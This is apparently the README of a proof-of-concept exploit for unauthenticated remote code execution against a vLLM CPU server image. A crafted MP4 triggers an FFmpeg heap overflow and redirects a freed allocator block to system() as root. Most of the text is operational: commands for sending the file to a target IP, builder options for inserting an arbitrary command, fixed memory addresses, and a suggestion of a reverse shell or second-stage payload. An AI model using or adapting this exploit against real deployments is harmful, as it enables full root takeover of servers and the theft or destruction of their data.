# vLLM MOV tenc/senc media RCE - Minimal reproduction

Target: `vllm/vllm-openai-cpu:latest` (vLLM 0.34.0, amd64; FFmpeg 8.1.x via the
OpenCV wheel; static non-PIE CPython).

Unauthenticated. Requires a model capable of video input.

## Run

```bash
docker compose up -d
# wait until the model is served:
until curl -sf http://127.0.0.1:8000/v1/models >/dev/null; do sleep 5; done

# from any host that can reach the target's TCP 8000:
python3 send.py <target-ip> 8000 Qwen/Qwen2.5-VL-3B-Instruct drain.mp4

# on the target host: read the marker from the stopped container
docker cp vllm:/tmp/pwned_s2 -
# -> uid=0(root) gid=0(root) groups=0(root)
```

The server drops the connection and exits 139 after the command; the marker is
already written, so `docker cp` works on the stopped container.

`--max-model-len 2048`, `--enforce-eager`, `--limit-mm-per-prompt ...` and the
`VLLM_CPU_*` env values are CPU-startup conveniences (the default video-model
encoder profiling is slow/large on CPU). They do not affect the media loader, the
worker pool, or the exploit path and can be dropped on a GPU / smaller model.


## Notes

- Fixed `.bss`/`_PyRuntime`/`system@plt` addresses are for this amd64 CPU image.
- The process aborts after the command; use a detached second stage for a real
  payload.

## Generating the MP4 with an arbitrary command

```bash
python3 build.py --cmd 'id>/tmp/pwned_s2' --out drain.mp4     # reproduces the shipped file
python3 build.py --cmd 'touch /tmp/pwned' --out /tmp/p.mp4    # any command, <=174 bytes
```

`build.py` constructs the fragmented MP4: the benign class-64 drain fragment, the
`tenc(16)`/`tenc(255)`, and the 4-sample `senc` that stages the two fixed-address
landings and plants the fake allocator block at `A0 = _PyRuntime.mem.ctx`
(`obj.free = system@plt`, `obj.ctx = A0+0x50` where the command lives).

Options: `--cmd TEXT`, `--out PATH`, `--drain N` (default 2000 drain samples),
`--x1/--w1/--a0` (fixed image addresses; defaults are for the amd64 CPU image).

The command runs as root, so it must fit in the 174 bytes after `A0+0x50`; use a
short reverse shell or a detached second stage.

## Process of Discovery

- I was looking at the [ZeroDay Cloud Black Hat competition](https://www.zeroday.cloud/2026-competition).
- vLLM was one of the targets which I was interested in.
- Looking at the [README](https://github.com/wiz-sec-public/zeroday-cloud-2026/tree/main/vllm), it stated that ffmpeg vulnerabilities are excluded
- That's kinda stupid. As long as you can get RCE, who cares where the vulnerability comes from.
- So I started poking at ffmpeg 8.1.x which is the version used by vLLM.
- Crawl through the commits from that point onwards to find bugs that weren't backported.
- Hit `ae348e4aa2`

```
Fixes: heap-buffer-overflow (write)
Fixes: gSJzpqrLJWHW
Fixes: ANT-2026-B5JD9MD9-poc17.mp4
Fixes: ANT-2026-B5JD9MD9-poc255.mp4
```

- Suggests that the vulnerability was first found by Anthropic. Because no CVE was issued, not backported & vLLM not updated.
- Threw a bunch of tokens to weaponize it into an actual RCE.
